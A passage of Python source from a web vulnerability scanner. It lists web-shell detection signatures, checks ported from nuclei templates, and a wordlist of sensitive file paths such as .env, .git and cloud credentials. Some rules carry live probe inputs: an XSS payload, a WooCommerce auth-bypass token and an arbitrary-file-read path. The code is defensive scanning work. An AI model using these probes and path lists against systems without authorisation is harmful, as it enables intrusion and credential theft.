        "description": 'PHP-Shell Console Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['PHP Shell', 'Run command'], 'condition': 'and'}],
    },
    {
        "id": 'webshell-adminer-drop', "name": 'Adminer dropped as a shell',
        "severity": 'high', "path": '/adminer-4.8.1.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Adminer dropped as a shell. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Adminer', 'adminer.org'], 'condition': 'and'}],
    },
    {
        "id": 'webshell-uploader', "name": 'File Uploader Backdoor Present',
        "severity": 'critical', "path": '/up.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'File Uploader Backdoor Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Uploader by', 'upload shell', 'Simple Uploader', 'Mass Uploader'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-bypass', "name": 'Symlink/Bypass Shell Present',
        "severity": 'critical', "path": '/bypass.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Symlink/Bypass Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Symlink Bypass', 'bypass shell', 'Symlink Manager'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-wordpress-plugin', "name": 'Backdoored WordPress Plugin Shell',
        "severity": 'critical', "path": '/wp-content/plugins/hello.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Backdoored WordPress Plugin Shell. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Web Shell by', 'c99shell', 'eval(base64_decode', 'FilesMan'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-404-decoy', "name": 'Backdoor disguised as 404 handler',
        "severity": 'critical', "path": '/404.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Backdoor disguised as 404 handler. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Web Shell by', 'c99shell', 'FilesMan', 'eval(base64_decode', 'p0wny@shell'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-wp-config-decoy', "name": 'Backdoor disguised as wp-config',
        "severity": 'critical', "path": '/wp-content/wp-config.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Backdoor disguised as wp-config. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Web Shell by', 'c99shell', 'FilesMan', 'eval(base64_decode'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-jsp', "name": 'JSP Web Shell Present',
        "severity": 'critical', "path": '/cmd.jsp',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'JSP Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Runtime.getRuntime().exec', 'JSP Shell', 'jsp shell', 'cmdExec'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-aspx', "name": 'ASPX Web Shell Present',
        "severity": 'critical', "path": '/cmd.aspx',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'ASPX Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['ASPX Shell', 'aspxspy', 'ASPXSpy', 'Process.Start('], 'condition': 'or'}],
    },
    {
        "id": 'webshell-antsword-proxy', "name": 'AntSword Proxy Backdoor Present',
        "severity": 'critical', "path": '/.antproxy.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'AntSword Proxy Backdoor Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['antproxy', 'antsword', 'AntSword'], 'condition': 'or'}],
    },
    {
        "id": 'commax-credentials-disclosure', "name": 'COMMAX Smart Home Ruvie CCTV Bridge DVR - RTSP Credentials Disclosure',
        "severity": 'critical', "path": '/overview.asp',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'COMMAX Smart Home Ruvie CCTV Bridge DVR - RTSP Credentials Disclosure (ported from nuclei template http/vulnerabilities/other/commax-credentials-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['DVR Lists', 'rtsp://', 'login_check.js', 'MAX USER :'], 'condition': 'and'}],
    },
    {
        "id": 'wp-woocommerce-email-verification', "name": 'Email Verification for WooCommerce < 1.8.2 - Loose Comparison to Authentication ',
        "severity": 'critical', "path": '/my-account/?alg_wc_ev_verify_email=eyJpZCI6MSwiY29kZSI6MH0=',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Email Verification for WooCommerce < 1.8.2 - Loose Comparison to Authentication Bypass (ported from nuclei template http/vulnerabilities/wordpress/wp-woocommerce-email-verification.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Your account has been activated!', 'From your account dashboard you can view your'], 'condition': 'and'}],
    },
    {
        "id": 'dot-credentials-exposure', "name": 'Dot Credentials - Exposure',
        "severity": 'high', "path": '/.credentials',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Dot Credentials - Exposure (ported from nuclei template http/exposures/files/dot-credentials-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['client_id', 'client_secret', 'access_token', 'refresh_token', 'aws_access_key_id'], 'condition': 'or'}, {'type': 'word', 'part': 'all', 'words': ['<body', '<!DOCTYPE', '<script', '<?php'], 'condition': 'or'}, {'type': 'dsl', 'dsl': ['not_html']}],
    },
    {
        "id": 'easyimage-downphp-lfi', "name": 'EasyImage down.php - Arbitrary File Read',
        "severity": 'high', "path": '/application/down.php?dw=config/config.php',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'EasyImage down.php - Arbitrary File Read (ported from nuclei template http/vulnerabilities/other/easyimage-downphp-lfi.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['EasyImage'], 'condition': 'and'}],
    },
    {
        "id": 'laravel-passport-keys-exposed', "name": 'Laravel Passport - OAuth2 Keys Exposed',
        "severity": 'high', "path": '/storage/oauth-private.key',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Laravel Passport - OAuth2 Keys Exposed (ported from nuclei template http/misconfiguration/laravel-passport-keys-exposed.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['-----BEGIN RSA PRIVATE KEY-----', '-----BEGIN PUBLIC KEY-----'], 'condition': 'or'}, {'type': 'word', 'part': 'all', 'words': ['<!DOCTYPE'], 'condition': 'or'}, {'type': 'dsl', 'dsl': ['not_html']}],
    },
    {
        "id": 'lucee-unset-credentials', "name": 'Lucee - Unset Credentials',
        "severity": 'high', "path": '/lucee/admin/web.cfm',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Lucee - Unset Credentials (ported from nuclei template http/vulnerabilities/other/lucee-unset-credentials.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Lucee', 'box">New Password</div>'], 'condition': 'and'}],
    },
    {
        "id": 'msmtp-config', "name": 'Msmtp - Config Exposure',
        "severity": 'high', "path": '/.msmtprc',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Msmtp - Config Exposure (ported from nuclei template http/exposures/configs/msmtp-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['account', 'host', 'from', 'auth'], 'condition': 'and'}, {'type': 'word', 'part': 'all', 'words': ['octet-stream'], 'condition': 'or'}, {'type': 'dsl', 'dsl': ['not_html']}],
    },
    {
        "id": 'qihang-media-disclosure', "name": 'QiHang Media Web Digital Signage 3.0.9 - Cleartext Credentials Disclosure',
        "severity": 'high', "path": '/xml/User/User.xml',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'QiHang Media Web Digital Signage 3.0.9 - Cleartext Credentials Disclosure (ported from nuclei template http/vulnerabilities/other/qihang-media-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<?xml version', 'account='], 'condition': 'and'}],
    },
    {
        "id": 'rubygems-credentials-exposure', "name": 'Ruby Gem::ConfigFile Credential - Exposure',
        "severity": 'high', "path": '/.gem/credentials',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Ruby Gem::ConfigFile Credential - Exposure (ported from nuclei template http/exposures/files/rubygems-credentials-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': [':rubygems_api_key:'], 'condition': 'or'}, {'type': 'word', 'part': 'all', 'words': ['<body', '<!DOCTYPE', '<script', '<?php'], 'condition': 'or'}],
    },
    {
        "id": 'sick-beard-xss', "name": 'Sickbeard - Cross-Site Scripting',
        "severity": 'high', "path": '/config/postProcessing/testNaming?pattern=%3Csvg/onload=alert(document.domain)%3E',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Sickbeard - Cross-Site Scripting (ported from nuclei template http/vulnerabilities/other/sick-beard-xss.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<svg/onload=alert(document.domain)>'], 'condition': 'or'}],
    },
    {
        "id": 'solar-log-authbypass', "name": 'Solar-Log 500 2.8.2 - Incorrect Access Control',
        "severity": 'high', "path": '/lan.html',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Solar-Log 500 2.8.2 - Incorrect Access Control (ported from nuclei template http/vulnerabilities/other/solar-log-authbypass.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['IPC@CHIP'], 'condition': 'and'}, {'type': 'word', 'part': 'all', 'words': ['Solare Datensysteme GmbH', 'mailto:info@solar-log.com'], 'condition': 'and'}],
    },
    {
        "id": 'terraform-tfstate-exposure', "name": 'Terraform State - File Exposure',
        "severity": 'high', "path": '/terraform.tfstate',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Terraform State - File Exposure (ported from nuclei template http/exposures/files/terraform-tfstate-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"outputs"', '"resources"'], 'condition': 'and'}],
    },
    {
        "id": 'unauth-hoteldruid-panel', "name": 'Hoteldruid Management Panel Access',
        "severity": 'high', "path": '/hoteldruid/inizio.php',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Hoteldruid Management Panel Access (ported from nuclei template http/vulnerabilities/other/unauth-hoteldruid-panel.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title> HotelDruid </title>', '<b>INSERT:</b>', '<b>TABLES:</b>'], 'condition': 'and'}],
    },
    {
        "id": 'unauth-wavink-panel', "name": 'Wavlink Panel - Unauthenticated Access',
        "severity": 'high', "path": '/wifi_base.shtml',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Wavlink Panel - Unauthenticated Access (ported from nuclei template http/misconfiguration/unauth-wavink-panel.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>APP</title>'], 'condition': 'or'}, {'type': 'word', 'part': 'all', 'words': ['var passphraseKey12="";'], 'condition': 'or'}],
    },
    # REMOVED: wordpress-click2shell. It matched a line of WordPress core's own
    # wp-admin/js/theme.js, which ships with every install, so it fired on
    # 100% of WordPress sites -- confirmed against a stock 6.7.10. A signature
    # with no discriminating power is not a detection, it is a constant, and
    # the real issue is version-bound in a way this rule never expressed.

    {
        "id": 'wordpress-total-upkeep-backup-download', "name": 'WordPress Total Upkeep Database and Files Backup Download',
        "severity": 'high', "path": '/wp-content/plugins/boldgrid-backup/cron/restore-info.json',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'WordPress Total Upkeep Database and Files Backup Download (ported from nuclei template http/vulnerabilities/wordpress/wordpress-total-upkeep-backup-download.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"filepath"', '/wp-content/boldgrid_backup_'], 'condition': 'and'}, {'type': 'dsl', 'dsl': ['not_html']}],
    },
    {
        "id": 'wp-config-setup', "name": 'WordPress Setup Configuration',
        "severity": 'high', "path": '/wp-admin/setup-config.php?step=1',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'WordPress Setup Configuration (ported from nuclei template http/vulnerabilities/wordpress/wp-config-setup.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Below you should enter your database connection details.'], 'condition': 'or'}],
    },
    {
        "id": 'hashicorp-consul-unauth', "name": 'Hashicorp Consul API Unauthenticated',
        "severity": 'medium', "path": '/v1/health/service/consul',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Hashicorp Consul API Unauthenticated (ported from nuclei template http/misconfiguration/hashicorp-consul-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Node', 'Service', 'consul-network-segment'], 'condition': 'and'}],
    },
    {
        "id": 'unauthenticated-duplicator-disclosure', "name": 'WordPress Duplicator Plugin - Information disclosure',
        "severity": 'medium', "path": '/wp-content/backups-dup-lite/tmp/',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'WordPress Duplicator Plugin - Information disclosure (ported from nuclei template http/vulnerabilities/wordpress/unauthenticated-duplicator-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of /wp-content/backups-dup-lite/'], 'condition': 'or'}],
    },
    {
        "id": 'aem-osgi-bundles', "name": 'Adobe AEM Installed OSGI Bundles',
        "severity": 'low', "path": '/bin.tidy.infinity.json',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Adobe AEM Installed OSGI Bundles (ported from nuclei template http/misconfiguration/aem/aem-osgi-bundles.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"jcr:primaryType":', '"jcr:uuid":'], 'condition': 'and'}, {'type': 'dsl', 'dsl': ['not_html']}],
    },
    {
        "id": 'database-credentials', "name": 'Database Credentials File Exposure',
        "severity": 'low', "path": '/database_credentials.inc',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Database Credentials File Exposure (ported from nuclei template http/exposures/files/database-credentials.yaml)',
        "matchers": [{'type': 'status', 'status': [200, 401, 403]}, {'type': 'word', 'part': 'all', 'words': ['DATABASE_USER', 'DB_USER'], 'condition': 'or'}, {'type': 'word', 'part': 'all', 'words': ['DATABASE_PASS', 'DB_PASS', 'PASS'], 'condition': 'or'}, {'type': 'word', 'part': 'all', 'words': ['Access denied', 'Unauthorized'], 'condition': 'or'}],
    },
    {
        "id": 'dlink-unauth-cgi-script', "name": 'D-Link DNS Series  CGI Script - Unauthenticated',
        "severity": 'low', "path": '/cgi-bin/info.cgi',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'D-Link DNS Series  CGI Script - Unauthenticated (ported from nuclei template http/misconfiguration/dlink-unauth-cgi-script.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Product=', 'Model='], 'condition': 'and'}],
    },
    {
        "id": 'intelbras-dvr-unauth', "name": 'Intelbras DVR - Unrestricted Access',
        "severity": 'low', "path": '/cap.js',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Intelbras DVR - Unrestricted Access (ported from nuclei template http/misconfiguration/intelbras-dvr-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['var talkTypes=', 'var userInfo='], 'condition': 'and'}],
    },
    {
        "id": 'shell-history', "name": 'Shell History',
        "severity": 'low', "path": '/.bash_history',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Shell History (ported from nuclei template http/misconfiguration/shell-history.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['mkdir', 'chmod', 'nano', 'pico', 'sudo', 'ps aux', 'logout'], 'condition': 'or'}, {'type': 'word', 'part': 'all', 'words': ['<?xml', '<env', 'application/javascript', 'image/'], 'condition': 'or'}, {'type': 'dsl', 'dsl': ['not_html']}],
    },
    {
        "id": 'unauthenticated-nginx-dashboard', "name": 'Nginx Dashboard',
        "severity": 'low', "path": '/dashboard.html',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'Nginx Dashboard (ported from nuclei template http/misconfiguration/unauthenticated-nginx-dashboard.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Nginx+ Dashboard'], 'condition': 'or'}],
    },
    {
        "id": 'victoriametrics-vmagent-api-exposure', "name": 'VictoriaMetrics vmagent - Unauthenticated Targets Exposure',
        "severity": 'low', "path": '/api/v1/targets',
        "matchers_condition": 'and', "origin": 'nuclei',
        "description": 'VictoriaMetrics vmagent - Unauthenticated Targets Exposure (ported from nuclei template http/exposures/apis/victoriametrics-vmagent-api-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"activeTargets"'], 'condition': 'or'}, {'type': 'word', 'part': 'all', 'words': ['X-Server-Hostname'], 'condition': 'or'}],
    },
]


# ═══════════════════════════════════════════════════════════════
# ONE RULE ENGINE: the exposure list and the template checks as rules
# ═══════════════════════════════════════════════════════════════
#
# The scanner used to have four layers: the rule playbook, a hand-written path
# list, ~45 "exploit template" functions and ~20 "recent CVE" functions, each
# with its own fetch helper and its own false-positive guards. They are rules
# now, run by _run_vuln_rules with one set of guards and one true count. Only
# two checks stay as code because they need several dependent requests
# (Spring4Shell and the Next.js middleware bypass), see _nuclei_code_checks.
#
# Extra rule fields used here (all optional):
#   source        label shown on findings ("exposure_list", "exploit_template", ...)
#   schemes       ("http",) for services that only speak plain HTTP
#   port          a side port; raw: send the path exactly as written
#   usable        reject status >= 500, bodies under 40 bytes and the homepage
#                 served again for an unknown path
#   own_page_ok   the site's own branded page is valid evidence (an RSS feed)
#   scrub_base    also remove the domain's first label before matching
#   extract       {"regex", "part", "default"}: fills {v} in name/description
#   group         several rules, one finding: the first rule (in list order)
#                 that fires wins, so path fallbacks report once
#   on_blocked    "demote": a 401/403 becomes an info/low "path may exist"
#                 finding, after a budgeted 403-bypass attempt
#   on_5xx        a 500 becomes a low "server error" finding
#   fp            attach a body fingerprint (used to drop uniform answers)

EXPOSURE_PATHS = [
    # ── Environment & Secrets ──
    ("/.env",                         "Environment File Exposed",             "critical"),
    ("/.env.local",                   ".env.local Exposed",                   "critical"),
    ("/.env.production",              ".env.production Exposed",              "critical"),
    ("/.env.backup",                  ".env Backup Exposed",                  "critical"),
    ("/.env.dev",                     ".env.dev Exposed",                     "critical"),
    ("/.env.staging",                 ".env.staging Exposed",                 "critical"),
    ("/.env.example",                 ".env.example Exposed",                 "medium"),
    ("/config.env",                   "config.env Exposed",                   "critical"),
    ("/.npmrc",                       ".npmrc (npm credentials) Exposed",     "high"),
    ("/.pyc",                         "Python compiled file Exposed",         "medium"),
    ("/config.yaml",                  "config.yaml Exposed",                  "high"),
    ("/config.yml",                   "config.yml Exposed",                   "high"),
    ("/application.properties",       "Spring Properties Exposed",            "high"),
    ("/application.yml",              "Spring YAML Config Exposed",           "high"),
    ("/settings.py",                  "Django Settings Exposed",              "high"),
    ("/local_settings.py",            "Django Local Settings Exposed",        "critical"),
    ("/secrets.yaml",                 "Secrets YAML Exposed",                 "critical"),
    ("/credentials.json",             "Credentials JSON Exposed",             "critical"),
    ("/service-account.json",         "GCP Service Account Key Exposed",      "critical"),
    ("/firebase.json",                "Firebase Config Exposed",              "high"),
    ("/.firebase",                    ".firebase Config Exposed",             "high"),
    # ── Git / Source Control ──
    ("/.git/config",                  ".git Config Exposed",                  "critical"),
    ("/.git/HEAD",                    ".git HEAD Exposed",                    "critical"),
    ("/.git/COMMIT_EDITMSG",          ".git Commit Message Exposed",          "high"),
    ("/.git/index",                   ".git Index Exposed",                   "high"),
    ("/.git/logs/HEAD",               ".git Log Exposed",                     "high"),
    ("/.gitignore",                   ".gitignore Exposed",                   "low"),
    ("/.svn/entries",                 "SVN Entries Exposed",                  "high"),
    ("/.svn/wc.db",                   "SVN Database Exposed",                 "high"),
    ("/.hg/hgrc",                     "Mercurial Config Exposed",             "high"),
    # ── Database Backups ──
    ("/backup.sql",                   "SQL Backup Exposed",                   "critical"),
    ("/dump.sql",                     "SQL Dump Exposed",                     "critical"),
    ("/database.sql",                 "Database SQL Exposed",                 "critical"),
    ("/db.sql",                       "DB SQL Backup Exposed",                "critical"),
    ("/backup.zip",                   "Backup ZIP Exposed",                   "critical"),
    ("/backup.tar.gz",                "Backup TAR Exposed",                   "critical"),
    ("/site.tar.gz",                  "Site Archive Exposed",                 "critical"),
    ("/www.tar.gz",                   "www Archive Exposed",                  "critical"),
    ("/db.sqlite",                    "SQLite Database Exposed",              "critical"),
    ("/db.sqlite3",                   "SQLite3 Database Exposed",             "critical"),
    ("/data.db",                      "Data Database Exposed",                "critical"),
    # ── WordPress ──
    ("/wp-admin/",                    "WordPress Admin Panel",                "medium"),
    ("/wp-login.php",                 "WordPress Login Page",                 "low"),
    ("/wp-config.php.bak",            "WP Config Backup Exposed",             "critical"),
    ("/wp-config.php~",               "WP Config Backup (~) Exposed",         "critical"),
    ("/wp-config.php.orig",           "WP Config Orig Exposed",               "critical"),
    ("/wp-content/debug.log",         "WordPress Debug Log Exposed",          "high"),
    ("/wp-content/uploads/",          "WordPress Uploads Accessible",         "medium"),
    ("/wp-json/wp/v2/users",          "WordPress Users API (REST)",           "medium"),
    ("/wp-json/wp/v2/posts",          "WordPress Posts API (REST)",           "info"),
    ("/xmlrpc.php",                   "WordPress XMLRPC Enabled",             "medium"),
    ("/wp-cron.php",                  "WordPress Cron Exposed",               "low"),
    ("/readme.html",                  "WordPress Readme (version leak)",      "info"),
    ("/license.txt",                  "WordPress License (version leak)",     "info"),
    ("/wp-includes/version.php",      "WordPress Version File Exposed",       "medium"),
    # ── Admin & Control Panels ──
    ("/admin/",                       "Admin Panel",                          "medium"),
    ("/administrator/",               "Administrator Panel",                  "medium"),
    ("/admin/login",                  "Admin Login Page",                     "medium"),
    ("/phpmyadmin/",                  "phpMyAdmin Exposed",                   "critical"),
    ("/pma/",                         "phpMyAdmin (pma) Exposed",             "critical"),
    ("/phpmyadmin/index.php",         "phpMyAdmin Index",                     "critical"),
    ("/adminer.php",                  "Adminer DB Tool Exposed",              "critical"),
    ("/adminer/",                     "Adminer Directory Exposed",            "critical"),
    ("/manager/html",                 "Tomcat Manager Exposed",               "critical"),
    ("/manager/status",               "Tomcat Status Exposed",                "high"),
    ("/jenkins/",                     "Jenkins CI Exposed",                   "high"),
    ("/jenkins/login",                "Jenkins Login",                        "high"),
    ("/grafana/login",                "Grafana Login",                        "high"),
    ("/kibana/",                      "Kibana Dashboard Exposed",             "high"),
    ("/solr/",                        "Apache Solr Admin Exposed",            "high"),
    ("/console",                      "Console Exposed",                      "high"),
    ("/cpanel/",                      "cPanel Exposed",                       "high"),
    ("/webmin/",                      "Webmin Exposed",                       "critical"),
    ("/_profiler/",                   "Symfony Profiler Exposed",             "high"),
    # ── Debug & Information Disclosure ──
    ("/phpinfo.php",                  "phpinfo() Exposed",                    "high"),
    ("/info.php",                     "phpinfo (info.php) Exposed",           "high"),
    ("/test.php",                     "test.php Exposed",                     "medium"),
    ("/server-status",                "Apache server-status Exposed",         "medium"),
    ("/server-info",                  "Apache server-info Exposed",           "medium"),
    ("/trace",                        "HTTP TRACE Enabled",                   "medium"),
    ("/debug",                        "Debug Endpoint Exposed",               "high"),
    ("/debug/vars",                   "Go debug/vars Exposed",                "high"),
    ("/debug/pprof",                  "Go pprof Exposed",                     "high"),
    ("/error_log",                    "Error Log Exposed",                    "high"),
    ("/logs/error.log",               "Error Log File Exposed",               "high"),
    ("/log/error.log",                "Error Log Exposed",                    "high"),
    ("/storage/logs/laravel.log",     "Laravel Log Exposed",                  "high"),
    ("/_/metrics",                    "Metrics Endpoint Exposed",             "medium"),
    # ── Spring Boot Actuator ──
    ("/actuator",                     "Spring Actuator Root Exposed",         "high"),
    ("/actuator/env",                 "Spring Actuator /env (secrets!)",      "critical"),
    ("/actuator/health",              "Spring Actuator /health",              "medium"),
    ("/actuator/metrics",             "Spring Actuator /metrics",             "medium"),
    ("/actuator/mappings",            "Spring Actuator /mappings",            "medium"),
    ("/actuator/beans",               "Spring Actuator /beans",               "medium"),
    ("/actuator/dump",                "Spring Actuator /dump",                "high"),
    ("/actuator/trace",               "Spring Actuator /trace",               "high"),
    ("/actuator/shutdown",            "Spring Actuator /shutdown (!)",        "critical"),
    # ── API & Documentation ──
    ("/graphql",                      "GraphQL Endpoint",                     "medium"),
    ("/graphiql",                     "GraphiQL IDE Exposed",                 "high"),
    ("/playground",                   "GraphQL Playground Exposed",           "high"),
    ("/swagger-ui.html",              "Swagger UI Exposed",                   "medium"),
    ("/swagger-ui/",                  "Swagger UI (alt) Exposed",             "medium"),
    ("/swagger.json",                 "Swagger JSON Exposed",                 "medium"),
    ("/swagger.yaml",                 "Swagger YAML Exposed",                 "medium"),
    ("/api-docs",                     "OpenAPI Docs Exposed",                 "medium"),
    ("/api-docs.json",                "OpenAPI JSON Exposed",                 "medium"),
    ("/openapi.json",                 "OpenAPI Spec Exposed",                 "medium"),
    ("/openapi.yaml",                 "OpenAPI YAML Exposed",                 "medium"),
    ("/.well-known/openid-configuration", "OIDC Config Exposed",             "low"),
    ("/.well-known/jwks.json",        "JWKS (JWT Keys) Exposed",              "medium"),
    # ── Cloud & Infrastructure ──
    ("/docker-compose.yml",           "Docker Compose File Exposed",          "high"),
    ("/docker-compose.yaml",          "Docker Compose YAML Exposed",          "high"),
    ("/Dockerfile",                   "Dockerfile Exposed",                   "medium"),
    ("/.dockerenv",                   "Docker Environment File",              "medium"),
    ("/kubernetes.yml",               "Kubernetes Config Exposed",            "high"),
    ("/.kube/config",                 "Kubernetes Config File Exposed",       "critical"),
    ("/terraform.tfvars",             "Terraform Vars Exposed",               "critical"),
    ("/terraform.tfstate",            "Terraform State Exposed",              "critical"),
    ("/ansible.cfg",                  "Ansible Config Exposed",               "high"),
    # ── Sensitive Files & Configs ──
    ("/.htpasswd",                    ".htpasswd Credentials Exposed",        "critical"),
    ("/.htaccess",                    ".htaccess Exposed",                    "medium"),
    ("/web.config",                   "IIS web.config Exposed",               "high"),
    ("/WEB-INF/web.xml",              "Java WEB-INF/web.xml Exposed",         "critical"),
    ("/WEB-INF/classes/",             "Java Classes Directory Exposed",       "critical"),
    ("/.DS_Store",                    ".DS_Store (macOS) Exposed",            "medium"),
    ("/Thumbs.db",                    "Thumbs.db Exposed",                    "low"),
    ("/crossdomain.xml",              "crossdomain.xml Present",              "low"),
    ("/clientaccesspolicy.xml",       "Silverlight Policy Exposed",           "low"),
    ("/package.json",                 "package.json Exposed",                 "medium"),
    ("/composer.json",                "composer.json Exposed",                "low"),
    ("/Gemfile",                      "Gemfile Exposed",                      "low"),
    ("/requirements.txt",             "requirements.txt Exposed",             "low"),
    # ── Security & Disclosure ──
    ("/.well-known/security.txt",     "security.txt Present",                 "info"),
    ("/security.txt",                 "security.txt (alt) Present",           "info"),
    ("/robots.txt",                   "robots.txt Present",                   "info"),
    ("/sitemap.xml",                  "sitemap.xml Present",                  "info"),
    # ── CI/CD & DevOps ──
    ("/.travis.yml",                  "Travis CI Config Exposed",             "medium"),
    ("/.circleci/config.yml",         "CircleCI Config Exposed",              "medium"),
    ("/.github/workflows/",           "GitHub Actions Workflows",             "low"),
    ("/Jenkinsfile",                  "Jenkinsfile Exposed",                  "medium"),
    ("/.gitlab-ci.yml",               "GitLab CI Config Exposed",             "medium"),
    # ── Misc ──
    ("/humans.txt",                   "humans.txt Present",                   "info"),
    ("/CHANGELOG.md",                 "Changelog Exposed (version leak)",     "info"),
    ("/README.md",                    "README Exposed",                       "info"),
    ("/INSTALL.md",                   "Install Guide Exposed",                "low"),
]


def _exposure_rule(path, name, severity):
    m = [{"type": "status", "status": [200]},
         {"type": "size", "min_size": 50},
         {"type": "rawfile", "path": path},
         {"type": "not_echo", "path": path}]
    if path in ("/admin/", "/wp-admin/"):
        # an admin path must answer with a login page, not the homepage
        m.append({"type": "dsl", "dsl": [
            "contains(body[:500], 'login') or contains(body[:500], 'password') or "
            "contains(body[:500], 'admin') or contains(body[:500], 'sign in')"]})
    return {"id": "exposure:" + path, "name": name, "severity": severity, "path": path,
            "matchers_condition": "and", "matchers": m, "source": "exposure_list",
            "description": "HTTP 200 — {size} bytes", "on_blocked": "demote", "on_5xx": "low",
            "fp": True}


